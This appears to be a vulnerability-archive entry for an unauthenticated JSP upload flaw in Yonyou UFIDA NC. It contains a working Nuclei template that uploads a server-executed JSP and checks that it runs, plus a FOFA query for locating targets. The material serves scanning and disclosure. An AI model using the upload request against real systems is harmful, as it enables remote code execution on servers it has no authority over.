---
title: 'yonyou-nc-grouptemplet-fileupload: UFIDA NC Grouptemplet Interface - Unauthenticated File Upload'
cve: ''
severity: 高危
type: ''
vendor: yonyou
product: yonyou-nc-grouptemplet-fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-nc-grouptemplet-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/n03LxfKkE22hp8KfUQ_21xP4_V8hcZUdkK2XwXjMXknX0JPZ7BbiIG6K90LIkYoJ1ifu_Dv_4KzlEysoZFcAGLI9yjyacrw7uhs5AVGz05bCurRW-E4mwSTdUYoob8DjKMxx29dlNUdQZg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-nc-grouptemplet-fileupload.yaml
---

# yonyou-nc-grouptemplet-fileupload: UFIDA NC Grouptemplet Interface - Unauthenticated File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n03LxfKkE22hp8KfUQ_21xP4_V8hcZUdkK2XwXjMXknX0JPZ7BbiIG6K90LIkYoJ1ifu_Dv_4KzlEysoZFcAGLI9yjyacrw7uhs5AVGz05bCurRW-E4mwSTdUYoob8DjKMxx29dlNUdQZg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou-nc-grouptemplet-fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The UFIDA NC Grouptemplet Interface permits unauthenticated users to upload potentially malicious files.

## PoC

```yaml
id: yonyou-nc-grouptemplet-fileupload

info:
  name: UFIDA NC Grouptemplet Interface - Unauthenticated File Upload
  author: SleepingBag945
  severity: critical
  description: |
    The UFIDA NC Grouptemplet Interface permits unauthenticated users to upload potentially malicious files.
  reference:
    - https://www.seebug.org/vuldb/ssvid-99547
    - https://github.com/Augensternyu/POC-bomber/blob/main/pocs/redteam/yongyou_nc_fileupload_2022.py
  classification:
    cpe: cpe:2.3:a:yonyou:ufida-nc:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="用友-UFIDA-NC
    product: ufida-nc
    vendor: yonyou
  tags: yonyou,intrusive,ufida,fileupload,vuln

variables:
  v1: "{{rand_int(1,100)}}"

http:
  - raw:
      - |
        POST /uapim/upload/grouptemplet?groupid={{v1}}&fileType=jsp HTTP/1.1
        Host: {{Hostname}}
        Content-type: multipart/form-data; boundary=----------Ef1KM7GI3Ef1ei4Ij5ae0KM7cH2KM7

        ------------Ef1KM7GI3Ef1ei4Ij5ae0KM7cH2KM7
        Content-Disposition: form-data; name="upload"; filename="{{randstr_1}}.jsp"
        Content-Type: application/octet-stream

        <%out.println("{{randstr_2}}");%>
        ------------Ef1KM7GI3Ef1ei4Ij5ae0KM7cH2KM7--
      - |
        GET /uapim/static/pages/{{v1}}/head.jsp HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200"
          - "status_code_2 == 200 && contains(body_2,'{{randstr_2}}')"
        condition: and
# digest: 490a0046304402202534e2a332ffe6a1a0e1635a9e3b208ea41c9c80fdca0078685aff919ad28ef002206eefcad8484e5752a6460fd919ec4a466dbf82a0336f73ad3b89c1b40a3be89f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-nc-grouptemplet-fileupload-ufida-nc-grouptemplet-interface-unauthenticated-file-upl.yaml`](../../pocs/2025/2025_yonyou-nc-grouptemplet-fileupload-ufida-nc-grouptemplet-interface-unauthenticated-file-upl.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-nc-grouptemplet-fileupload.yaml
